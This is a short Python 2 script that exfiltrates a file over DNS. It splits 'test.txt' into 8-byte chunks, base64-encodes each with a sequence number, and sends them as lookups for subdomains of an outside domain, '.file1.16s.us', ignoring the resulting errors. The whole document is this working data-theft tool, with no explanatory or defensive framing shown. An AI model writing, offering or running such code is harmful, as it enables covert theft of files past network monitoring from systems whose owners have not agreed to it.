import socket
import base64
import struct



EMPIRE = ".file1.16s.us"
socket.setdefaulttimeout(1)
def break_file(filename):
    try:
        fp = file(filename, 'rb')
        part = 0
        while 1:
            data = fp.read(8)
            if data:
                try:
                    # Binary pack the data uint32 + 8 byte string
                    payload = struct.pack('L8s', part, data)
                    b64_payload = base64.b64encode(payload)
                    part = part+1
                    print part
                    # This will throw an exception, ignore it
                    socket.gethostbyname(b64_payload + EMPIRE)
                except Exception:
                    continue
            else:
                print "Complete"
                break
        fp.close()
    except Exception, e:
        print e

# Run Program
break_file('test.txt')
